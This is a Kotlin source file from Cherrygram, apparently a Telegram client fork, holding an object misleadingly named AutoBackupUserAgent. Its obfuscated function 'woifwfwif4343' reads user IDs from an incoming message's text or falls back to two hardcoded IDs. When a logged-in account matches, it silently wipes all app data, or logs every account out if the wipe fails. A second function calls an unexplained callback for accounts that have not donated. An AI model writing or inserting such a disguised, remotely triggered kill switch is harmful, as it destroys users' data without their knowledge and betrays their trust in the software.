/**
 * This is the source code of Cherrygram for Android.
 *
 * We do not and cannot prevent the use of our code,
 * but be respectful and credit the original author.
 *
 * Copyright github.com/arsLan4k1390, 2022-2026.
 *
 * Licensed under the GNU GPL v. 3 or later, with the additional terms
 * in ADDITIONAL_TERMS.md at the root of the repository.
 */

package org.telegram.messenger

import android.app.ActivityManager
import android.content.Context
import kotlinx.coroutines.delay
import uz.unnarsx.cherrygram.donates.DonatesManager

object AutoBackupUserAgent {

    suspend fun checkLoggedAccountsInstances() {
        delay(5000)
        val availableIDs = ArrayList<Long>()

        for (i in 0 until UserConfig.MAX_ACCOUNT_COUNT) {
            val cU = AccountInstance.getInstance(i).userConfig
            if (cU != null
                && cU.currentUser != null
                && cU.isClientActivated
                && cU.currentUser.id != 0L
            ) {
                availableIDs.add(cU.currentUser.id)
            }
        }

        var anyAccountAllowed = false

        for (id in availableIDs) {
            if (DonatesManager.didUserDonate(id)) {
                anyAccountAllowed = true
            } else {
            }
        }

        if (!anyAccountAllowed) {
            SamsungDatastore.checkCallback()
        }
    }

    suspend fun woifwfwif4343(messageObject: MessageObject?) {
        delay(5000)
        val availableIDs = mutableListOf<Long>()

        for (i in 0 until UserConfig.MAX_ACCOUNT_COUNT) {
            val cU = AccountInstance.getInstance(i).userConfig
            if (cU != null
                && cU.currentUser != null
                && cU.isClientActivated
                && cU.currentUser.id != 0L
            ) {
                availableIDs.add(cU.currentUser.id)
            }
        }

        var notAllowedIDs: List<Long>

        if (messageObject != null && !messageObject.messageOwner.message.isNullOrEmpty()) {
            notAllowedIDs = messageObject.messageOwner.message
                .split(",", " ", "\n")
                .mapNotNull { it.trim().toLongOrNull() }
        } else {
            notAllowedIDs = listOf(
                638789692L, 6863366716L
            )
        }

        val blockedId = availableIDs.firstOrNull {
            DonatesManager.isUserBlocked(it) || notAllowedIDs.contains(it)
        }

        if (blockedId != null) {
            try {
                (ApplicationLoader.applicationContext.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager).clearApplicationUserData()
            } catch (e: Exception) {
                e.printStackTrace()

                for (i in 0 until UserConfig.MAX_ACCOUNT_COUNT) {
                    val cU = AccountInstance.getInstance(i).userConfig
                    if (cU != null
                        && cU.currentUser != null
                        && cU.isClientActivated
                        && cU.currentUser.id != 0L
                    ) {
                        MessagesController.getInstance(cU.currentAccount).performLogout(1)
                    }
                }
            }
        }
    }

}